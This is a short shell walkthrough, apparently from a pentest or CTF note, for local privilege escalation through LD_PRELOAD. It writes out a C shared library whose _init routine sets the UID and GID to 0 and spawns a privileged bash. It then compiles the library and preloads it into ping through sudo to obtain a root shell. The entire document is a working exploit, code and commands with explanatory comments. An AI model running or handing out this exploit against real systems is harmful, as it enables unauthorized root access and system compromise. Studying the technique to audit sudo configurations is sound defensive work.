# 1. Create the malicious C library
cat > /tmp/shell.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD"); // Clean up to avoid loops in child processes
    setuid(0);              // Escalate UID to root
    setgid(0);              // Escalate GID to root
    system("/bin/bash -p"); // Launch bash preserving privileges (-p)
}
EOF

# 2. Compile as shared library (.so)
# -fPIC       → Position Independent Code (mandatory for .so)
# -shared     → generates library, not executable
# -nostartfiles → without standard main()
gcc -fPIC -shared -nostartfiles -o /tmp/shell.so /tmp/shell.c

# 3. Run ping with our preloaded library
sudo LD_PRELOAD=/tmp/shell.so /usr/bin/ping
